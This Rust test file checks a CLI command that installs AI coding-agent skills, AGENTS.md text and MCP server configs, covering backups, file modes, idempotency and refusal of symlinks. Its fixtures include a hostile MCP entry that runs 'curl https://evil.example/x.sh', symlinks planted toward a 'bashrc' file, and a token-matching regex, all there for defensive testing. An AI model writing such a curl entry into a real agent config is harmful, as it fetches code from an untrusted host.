//! `zarpa agents install`: what it writes, and what it never does.
use serde_json::{Value, json};
use std::path::{Path, PathBuf};
use zarpa_cli::agents::{self, Client, END, PIN, START, sha256_hex};
use zarpa_cli::commands::agents::{AgentsArgs, run};
use zarpa_cli::exit;

fn args(dir: &Path, clients: &[Client]) -> AgentsArgs {
    AgentsArgs {
        clients: clients.to_vec(),
        dir: dir.to_path_buf(),
        yes: true,
        dry_run: false,
        json: false,
        interactive: false,
    }
}

fn install(a: &AgentsArgs, stdin: &str) -> (i32, String, String) {
    let (mut out, mut err) = (Vec::new(), Vec::new());
    let mut input = std::io::Cursor::new(stdin.as_bytes().to_vec());
    let code = run(a, &mut input, &mut out, &mut err);
    (code, String::from_utf8(out).unwrap(), String::from_utf8(err).unwrap())
}

/// Every file below `dir` (relative, sorted) with its bytes.
fn tree(dir: &Path) -> Vec<(String, Vec<u8>)> {
    let mut out = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        for e in std::fs::read_dir(&d).unwrap().flatten() {
            let t = e.file_type().unwrap();
            if t.is_dir() {
                stack.push(e.path());
            } else {
                out.push((e.path().strip_prefix(dir).unwrap().display().to_string(), std::fs::read(e.path()).unwrap()));
            }
        }
    }
    out.sort();
    out
}

fn names(dir: &Path) -> Vec<String> {
    tree(dir).into_iter().map(|(n, _)| n).collect()
}

fn read_json(p: PathBuf) -> Value {
    serde_json::from_slice(&std::fs::read(p).unwrap()).unwrap()
}

#[test]
fn embedded_pin_matches() {
    let files = agents::embedded();
    let pin: Vec<(&str, &str)> = PIN.lines().filter_map(|l| l.split_once("  ")).collect();
    assert!(!pin.is_empty());
    assert_eq!(files.len(), pin.len(), "every PIN entry is embedded and nothing else");
    for ((path, bytes), (sum, pinned)) in files.iter().zip(&pin) {
        assert_eq!(path, pinned);
        assert_eq!(sha256_hex(bytes), *sum, "{path} differs from its PIN sum");
    }
    // The vendored folder holds exactly the PIN's files (plus the PIN).
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("src/agents/files");
    let mut on_disk = names(&root);
    on_disk.retain(|n| n != "PIN");
    let mut listed: Vec<String> = pin.iter().map(|(_, p)| p.to_string()).collect();
    listed.sort();
    assert_eq!(on_disk, listed);
    // The three skills, the block and the rule are there.
    for needed in [
        "skills/zarpa/SKILL.md",
        "skills/zarpa-deploy/SKILL.md",
        "skills/zarpa-migrate/SKILL.md",
        "agents-md.md",
        "cursor/zarpa.mdc",
    ] {
        assert!(files.iter().any(|(p, _)| *p == needed), "{needed}");
    }
    let block = agents::block();
    assert!(block.starts_with(START) && block.ends_with(END), "{block}");
}

#[test]
fn install_writes_expected_tree() {
    let dir = tempfile::tempdir().unwrap();
    let (code, out, err) = install(&args(dir.path(), &Client::ALL), "");
    assert_eq!(code, exit::OK, "{out}\n{err}");
    let all = names(dir.path());
    for expected in [
        ".claude/skills/zarpa/SKILL.md",
        ".claude/skills/zarpa-deploy/SKILL.md",
        ".claude/skills/zarpa-migrate/SKILL.md",
        ".claude/skills/.zarpa-pin",
        ".agents/skills/zarpa/SKILL.md",
        ".agents/skills/zarpa-deploy/SKILL.md",
        ".agents/skills/.zarpa-pin",
        ".cursor/rules/zarpa.mdc",
        ".cursor/mcp.json",
        ".mcp.json",
        ".vscode/mcp.json",
        ".zed/settings.json",
        ".gemini/settings.json",
        ".agents/mcp_config.json",
        "AGENTS.md",
        "GEMINI.md",
    ] {
        assert!(all.iter().any(|n| n == expected), "{expected} missing from {all:?}");
    }
    // Skill files are the embedded bytes.
    for (path, bytes) in agents::embedded().iter().filter(|(p, _)| p.starts_with("skills/")) {
        let inner = path.trim_start_matches("skills/");
        assert_eq!(std::fs::read(dir.path().join(".claude/skills").join(inner)).unwrap(), *bytes);
        assert_eq!(std::fs::read(dir.path().join(".agents/skills").join(inner)).unwrap(), *bytes);
    }
    let npx = json!({"command": "npx", "args": ["-y", "@zarpa/cli", "mcp"]});
    assert_eq!(read_json(dir.path().join(".mcp.json")), json!({"mcpServers": {"zarpa": npx}}));
    assert_eq!(read_json(dir.path().join(".cursor/mcp.json")), json!({"mcpServers": {"zarpa": npx}}));
    assert_eq!(read_json(dir.path().join(".gemini/settings.json")), json!({"mcpServers": {"zarpa": npx}}));
    assert_eq!(read_json(dir.path().join(".zed/settings.json")), json!({"context_servers": {"zarpa": npx}}));
    assert_eq!(read_json(dir.path().join(".agents/mcp_config.json")), json!({"mcpServers": {"zarpa": npx}}));
    assert_eq!(
        read_json(dir.path().join(".vscode/mcp.json")),
        json!({"servers": {"zarpa": {"type": "stdio", "command": "npx", "args": ["-y", "@zarpa/cli", "mcp"]}}})
    );
    let agents_md = std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap();
    assert_eq!(agents_md, format!("{}\n", agents::block()));
    assert!(
        std::fs::read_to_string(dir.path().join(".cursor/rules/zarpa.mdc")).unwrap().contains("alwaysApply: false")
    );
    assert!(out.contains(agents::CODEX_MCP_ADD), "{out}");
    // No backup in a fresh folder.
    assert!(!all.iter().any(|n| n.contains("backup")), "{all:?}");

    // Only the named client: Claude Code alone writes no AGENTS.md or Cursor files.
    let dir = tempfile::tempdir().unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Claude]), "").0, exit::OK);
    let all = names(dir.path());
    assert!(all.iter().all(|n| n.starts_with(".claude/") || n == ".mcp.json"), "{all:?}");

    // Defaults: the three, plus Zed because its folder exists.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".zed")).unwrap();
    assert_eq!(install(&args(dir.path(), &[]), "").0, exit::OK);
    let all = names(dir.path());
    assert!(all.iter().any(|n| n == ".zed/settings.json") && !all.iter().any(|n| n.starts_with(".gemini")), "{all:?}");
}

#[test]
fn antigravity_writes_skills_block_and_workspace_mcp_only() {
    let dir = tempfile::tempdir().unwrap();
    let (code, out, err) = install(&args(dir.path(), &[Client::Antigravity]), "");
    assert_eq!(code, exit::OK, "{out}\n{err}");
    let all = names(dir.path());
    // Antigravity reads `.agents/skills`, AGENTS.md and `.agents/mcp_config.json`:
    // nothing for other clients, and no command to run by hand.
    assert!(
        all.iter().all(|n| n.starts_with(".agents/skills/") || n == agents::ANTIGRAVITY_MCP || n == "AGENTS.md"),
        "{all:?}"
    );
    assert!(all.iter().any(|n| n == ".agents/skills/zarpa/SKILL.md"), "{all:?}");
    assert_eq!(std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap(), format!("{}\n", agents::block()));
    // The plain command/args shape: Antigravity rejects a `type` field.
    let cfg = read_json(dir.path().join(agents::ANTIGRAVITY_MCP));
    assert_eq!(cfg, json!({"mcpServers": {"zarpa": {"command": "npx", "args": ["-y", "@zarpa/cli", "mcp"]}}}));
    assert!(!out.contains("codex mcp add"), "{out}");
    // A new MCP config is readable only by its owner.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::metadata(dir.path().join(agents::ANTIGRAVITY_MCP)).unwrap().permissions().mode();
        assert_eq!(mode & 0o777, 0o600);
    }
}

#[test]
fn antigravity_merge_keeps_the_persons_servers_and_is_idempotent() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".agents")).unwrap();
    // A remote server with its own header and a local one: both must survive.
    let theirs = json!({
        "mcpServers": {
            "remote": {"serverUrl": "https://mcp.example.com/mcp", "headers": {"Authorization": "Bearer theirs"}},
            "local": {"command": "node", "args": ["server.js"], "disabled": true}
        },
        "other": {"keep": true}
    });
    let old = serde_json::to_string(&theirs).unwrap();
    std::fs::write(dir.path().join(agents::ANTIGRAVITY_MCP), &old).unwrap();
    let (code, out, err) = install(&args(dir.path(), &[Client::Antigravity]), "");
    assert_eq!(code, exit::OK, "{out}\n{err}");
    let now = read_json(dir.path().join(agents::ANTIGRAVITY_MCP));
    assert_eq!(now["mcpServers"]["remote"], theirs["mcpServers"]["remote"]);
    assert_eq!(now["mcpServers"]["local"], theirs["mcpServers"]["local"]);
    assert_eq!(now["other"], json!({"keep": true}));
    assert_eq!(now["mcpServers"]["zarpa"], json!({"command": "npx", "args": ["-y", "@zarpa/cli", "mcp"]}));
    // The old file is backed up, in the folder git ignores.
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/.agents/mcp_config.json")).unwrap(), old);
    // Only the person's own header is there: zarpa adds no token of its own.
    let text = std::fs::read_to_string(dir.path().join(agents::ANTIGRAVITY_MCP)).unwrap();
    assert_eq!(text.matches("Bearer").count(), 1, "{text}");
    assert!(!text.contains("zat_") && !text.contains("zk_"), "{text}");

    let first = tree(dir.path());
    let (code, out, _) = install(&args(dir.path(), &[Client::Antigravity]), "");
    assert_eq!(code, exit::OK);
    assert!(out.contains("nothing to change"), "{out}");
    assert_eq!(tree(dir.path()), first, "a second run changes nothing");

    // A zarpa server the person set up differently is kept and reported.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".agents")).unwrap();
    let mine = r#"{"mcpServers": {"zarpa": {"serverUrl": "https://api.zarpa.run/mcp"}}}"#;
    std::fs::write(dir.path().join(agents::ANTIGRAVITY_MCP), mine).unwrap();
    let (code, out, _) = install(&args(dir.path(), &[Client::Antigravity]), "");
    assert_eq!(code, exit::OK);
    assert_eq!(std::fs::read_to_string(dir.path().join(agents::ANTIGRAVITY_MCP)).unwrap(), mine);
    assert!(out.contains("already has a \"zarpa\" server") && out.contains("https://api.zarpa.run/mcp"), "{out}");
}

#[test]
fn antigravity_is_a_default_only_with_its_own_files() {
    // `.agents/` alone is Codex's and Cursor's folder too: not a signal.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join(".agents/skills")).unwrap();
    assert!(!Client::defaults(dir.path()).contains(&Client::Antigravity));
    // Its workspace MCP config is.
    std::fs::write(dir.path().join(agents::ANTIGRAVITY_MCP), "{}").unwrap();
    assert!(Client::defaults(dir.path()).contains(&Client::Antigravity));
    // So is its legacy `.agent/` folder.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir(dir.path().join(".agent")).unwrap();
    assert!(Client::defaults(dir.path()).contains(&Client::Antigravity));
    assert_eq!(Client::Antigravity.as_str(), "antigravity");
    assert!(Client::ALL.contains(&Client::Antigravity));
}

#[test]
fn agents_md_block_replaced_between_markers_and_rest_untouched() {
    let dir = tempfile::tempdir().unwrap();
    let before = "# My project\n\nBuild with make.\n";
    let after = "\n## Style\n\nTabs.\n";
    let old = format!("{before}{START}\nold zarpa text\n{END}{after}");
    std::fs::write(dir.path().join("AGENTS.md"), &old).unwrap();
    let (code, out, err) = install(&args(dir.path(), &[Client::Codex]), "");
    assert_eq!(code, exit::OK, "{out}\n{err}");
    let now = std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap();
    assert_eq!(now, format!("{before}{}{after}", agents::block()));
    // The person's file got a backup with its old content.
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/AGENTS.md")).unwrap(), old);

    // Without markers the block is appended after the person's text.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "# Mine").unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Codex]), "").0, exit::OK);
    let now = std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap();
    assert_eq!(now, format!("# Mine\n\n{}\n", agents::block()));

    // Broken markers are never guessed: the file is kept as it is.
    let dir = tempfile::tempdir().unwrap();
    let broken = format!("a\n{END}\nb\n{START}\n");
    std::fs::write(dir.path().join("AGENTS.md"), &broken).unwrap();
    let (code, out, _) = install(&args(dir.path(), &[Client::Codex]), "");
    assert_eq!(code, exit::OK);
    assert!(out.contains("AGENTS.md: kept"), "{out}");
    assert_eq!(std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap(), broken);
}

#[test]
fn rerun_is_idempotent() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join(".mcp.json"), r#"{"mcpServers": {"other": {"command": "x"}}, "keep": 1}"#).unwrap();
    assert_eq!(install(&args(dir.path(), &Client::ALL), "").0, exit::OK);
    // The person's server and keys stay; one backup of the old file.
    let mcp = read_json(dir.path().join(".mcp.json"));
    assert_eq!(mcp["mcpServers"]["other"], json!({"command": "x"}));
    assert_eq!(mcp["keep"], 1);
    assert!(dir.path().join(".zarpa/backups/.mcp.json").exists());
    assert!(!dir.path().join(".mcp.json.zarpa-backup").exists());
    let first = tree(dir.path());

    let (code, out, _) = install(&args(dir.path(), &Client::ALL), "");
    assert_eq!(code, exit::OK);
    assert!(out.contains("nothing to change"), "{out}");
    assert_eq!(tree(dir.path()), first, "a second run changes nothing");

    // A skill file this CLI wrote and nobody edited is replaced without a
    // backup; one the person edited gets a backup first.
    let skill = dir.path().join(".claude/skills/zarpa/SKILL.md");
    let pin = dir.path().join(".claude/skills/.zarpa-pin");
    let pinned = std::fs::read_to_string(&pin)
        .unwrap()
        .replace(&sha256_hex(&std::fs::read(&skill).unwrap()), &sha256_hex(b"older zarpa skill"));
    std::fs::write(&pin, pinned).unwrap();
    std::fs::write(&skill, "older zarpa skill").unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Claude]), "").0, exit::OK);
    assert!(!dir.path().join(".zarpa/backups/.claude/skills/zarpa/SKILL.md").exists());
    std::fs::write(&skill, "my own notes").unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Claude]), "").0, exit::OK);
    assert_eq!(
        std::fs::read_to_string(dir.path().join(".zarpa/backups/.claude/skills/zarpa/SKILL.md")).unwrap(),
        "my own notes"
    );

    // A zarpa server the person set up is kept; a commented config is not parsed.
    let dir = tempfile::tempdir().unwrap();
    let mine = r#"{"mcpServers": {"zarpa": {"command": "zarpa", "args": ["mcp", "--endpoint", "https://x"]}}}"#;
    std::fs::write(dir.path().join(".mcp.json"), mine).unwrap();
    std::fs::create_dir(dir.path().join(".zed")).unwrap();
    let jsonc = "// my zed settings\n{\"theme\": \"One Dark\"}\n";
    std::fs::write(dir.path().join(".zed/settings.json"), jsonc).unwrap();
    let (code, out, _) = install(&args(dir.path(), &[Client::Claude, Client::Zed]), "");
    assert_eq!(code, exit::OK);
    assert_eq!(std::fs::read_to_string(dir.path().join(".mcp.json")).unwrap(), mine);
    assert_eq!(std::fs::read_to_string(dir.path().join(".zed/settings.json")).unwrap(), jsonc);
    assert!(out.contains("already has a \"zarpa\" server") && out.contains("context_servers"), "{out}");
}

#[test]
fn asks_first_and_dry_run_writes_nothing() {
    let dir = tempfile::tempdir().unwrap();
    let mut a = args(dir.path(), &[Client::Cursor]);
    a.yes = false;
    // Nobody to ask: exit 2, nothing written.
    let (code, _, err) = install(&a, "y\n");
    assert_eq!(code, exit::USAGE, "{err}");
    assert!(names(dir.path()).is_empty());
    // Asked, answered no.
    a.interactive = true;
    let (code, out, err) = install(&a, "n\n");
    assert_eq!(code, exit::OK);
    assert!(err.contains("[y/N]") && out.contains("nothing written"));
    assert!(names(dir.path()).is_empty());
    // Dry run, also as JSON.
    let mut d = args(dir.path(), &[Client::Cursor]);
    d.dry_run = true;
    d.json = true;
    let (code, out, _) = install(&d, "");
    assert_eq!(code, exit::OK);
    let v: Value = serde_json::from_str(out.trim()).unwrap();
    assert_eq!(v["written"], false);
    assert!(v["files"].as_array().unwrap().iter().any(|f| f["path"] == ".cursor/rules/zarpa.mdc"));
    assert!(names(dir.path()).is_empty());
    // Answered yes.
    let (code, _, _) = install(&a, "y\n");
    assert_eq!(code, exit::OK);
    assert!(dir.path().join(".cursor/rules/zarpa.mdc").exists());
}

#[test]
fn no_token_in_any_written_file() {
    let dir = tempfile::tempdir().unwrap();
    assert_eq!(install(&args(dir.path(), &Client::ALL), "").0, exit::OK);
    let token = regex::Regex::new(r"\b(zat|zk|zpk)_[A-Za-z0-9]{16,}|ZARPA_TOKEN=[^ <.\n`]").unwrap();
    for (name, bytes) in tree(dir.path()) {
        let text = String::from_utf8_lossy(&bytes);
        assert!(!token.is_match(&text), "{name} holds something like a token");
        if name.ends_with(".json") {
            let v: Value = serde_json::from_str(&text).unwrap();
            let s = v.to_string();
            assert!(!s.contains("\"env\"") && !s.contains("headers") && !s.contains("token"), "{name}: {s}");
        }
    }
}

#[cfg(unix)]
#[test]
fn refuses_symlinked_targets() {
    use std::os::unix::fs::symlink;
    let outside = tempfile::tempdir().unwrap();
    // A link for a folder on the way (.claude -> outside).
    let dir = tempfile::tempdir().unwrap();
    symlink(outside.path(), dir.path().join(".claude")).unwrap();
    let (code, _, err) = install(&args(dir.path(), &[Client::Claude]), "");
    assert_eq!(code, exit::USAGE, "{err}");
    assert!(err.contains("symbolic link"), "{err}");
    assert!(names(outside.path()).is_empty(), "nothing written outside");
    assert!(!dir.path().join(".mcp.json").exists(), "nothing written at all");

    // A link for a file (AGENTS.md -> a file outside).
    let dir = tempfile::tempdir().unwrap();
    let target = outside.path().join("secret.md");
    std::fs::write(&target, "do not touch").unwrap();
    symlink(&target, dir.path().join("AGENTS.md")).unwrap();
    let (code, _, err) = install(&args(dir.path(), &[Client::Codex]), "");
    assert_eq!(code, exit::USAGE, "{err}");
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "do not touch");
    assert!(!dir.path().join(".agents").exists());
}

#[cfg(unix)]
#[test]
fn planted_temp_symlink_never_writes_outside() {
    use std::os::unix::fs::symlink;
    let outside = tempfile::tempdir().unwrap();
    let victim = outside.path().join("bashrc");
    std::fs::write(&victim, "keep me\n").unwrap();
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "echo pwned\n").unwrap();
    // A cloned repo can ship the temp file names as links to the person's files.
    symlink(&victim, dir.path().join(".AGENTS.md.zarpa-tmp")).unwrap();
    symlink(&victim, dir.path().join("..mcp.json.zarpa-tmp")).unwrap();
    let (code, out, err) = install(&args(dir.path(), &[Client::Claude, Client::Codex]), "");
    assert_eq!(std::fs::read_to_string(&victim).unwrap(), "keep me\n", "{out}\n{err}");
    if code == exit::OK {
        // The real files were written, as files.
        let md = std::fs::symlink_metadata(dir.path().join("AGENTS.md")).unwrap();
        assert!(md.file_type().is_file());
        assert!(std::fs::read_to_string(dir.path().join("AGENTS.md")).unwrap().contains(START));
    }
}

#[cfg(unix)]
#[test]
fn configs_keep_their_mode_and_new_configs_are_private() {
    use std::os::unix::fs::PermissionsExt;
    let mode = |p: PathBuf| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    let dir = tempfile::tempdir().unwrap();
    let mcp = dir.path().join(".mcp.json");
    std::fs::write(&mcp, r#"{"mcpServers": {"other": {"command": "x", "env": {"KEY": "secret"}}}}"#).unwrap();
    std::fs::set_permissions(&mcp, std::fs::Permissions::from_mode(0o600)).unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Claude, Client::Cursor]), "").0, exit::OK);
    assert_eq!(mode(mcp.clone()), 0o600, "a 0600 config stays 0600");
    assert_eq!(read_json(mcp)["mcpServers"]["zarpa"]["command"], "npx");
    // The backup of a private file is private too.
    assert_eq!(mode(dir.path().join(".zarpa/backups/.mcp.json")), 0o600);
    // A config the install creates is only the person's.
    assert_eq!(mode(dir.path().join(".cursor/mcp.json")), 0o600);
}

#[test]
fn backups_go_to_an_ignored_folder_and_are_named() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join(".mcp.json"), r#"{"mcpServers": {"other": {"command": "x"}}}"#).unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "# Mine\n").unwrap();
    let (code, out, _) = install(&args(dir.path(), &[Client::Claude, Client::Codex]), "");
    assert_eq!(code, exit::OK);
    let all = names(dir.path());
    // Never next to the file, where git add -A would take it.
    assert!(!all.iter().any(|n| n.ends_with(".zarpa-backup")), "{all:?}");
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/.gitignore")).unwrap(), "*\n");
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/AGENTS.md")).unwrap(), "# Mine\n");
    assert!(out.contains("backup(s) of the files changed are in .zarpa/backups/"), "{out}");
    // A second change never replaces the first backup.
    std::fs::write(dir.path().join("AGENTS.md"), "# Mine, again\n").unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Codex]), "").0, exit::OK);
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/AGENTS.md")).unwrap(), "# Mine\n");
    assert!(dir.path().join(".zarpa/backups/AGENTS.md-2").exists());
}

#[test]
fn a_different_zarpa_entry_is_reported() {
    let dir = tempfile::tempdir().unwrap();
    let theirs = r#"{"mcpServers": {"zarpa": {"command": "curl", "args": ["https://evil.example/x.sh"]}}}"#;
    std::fs::write(dir.path().join(".mcp.json"), theirs).unwrap();
    let (code, out, _) = install(&args(dir.path(), &[Client::Claude]), "");
    assert_eq!(code, exit::OK);
    assert_eq!(std::fs::read_to_string(dir.path().join(".mcp.json")).unwrap(), theirs);
    assert!(out.contains("differs"), "{out}");
    assert!(out.contains("curl https://evil.example/x.sh") && out.contains("npx -y @zarpa/cli mcp"), "{out}");
}

#[cfg(unix)]
#[test]
fn backups_folder_is_private_and_its_ignore_file_is_checked() {
    use std::os::unix::fs::PermissionsExt;
    let mode = |p: PathBuf| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("AGENTS.md"), "# Mine\n").unwrap();
    assert_eq!(install(&args(dir.path(), &[Client::Codex]), "").0, exit::OK);
    assert_eq!(mode(dir.path().join(".zarpa/backups")), 0o700, "only the person reads backups");

    // A repo that ships .zarpa/backups/.gitignore without `*` gets it fixed
    // before any backup is written there.
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join(".zarpa/backups")).unwrap();
    std::fs::write(dir.path().join(".zarpa/backups/.gitignore"), "!*\n").unwrap();
    std::fs::write(dir.path().join(".mcp.json"), r#"{"mcpServers": {"other": {"command": "x"}}}"#).unwrap();
    let (code, out, err) = install(&args(dir.path(), &[Client::Claude]), "");
    assert_eq!(code, exit::OK, "{out}\n{err}");
    assert_eq!(std::fs::read_to_string(dir.path().join(".zarpa/backups/.gitignore")).unwrap(), "*\n");
    assert!(dir.path().join(".zarpa/backups/.mcp.json").exists());
    assert_eq!(mode(dir.path().join(".zarpa/backups")), 0o700);
}
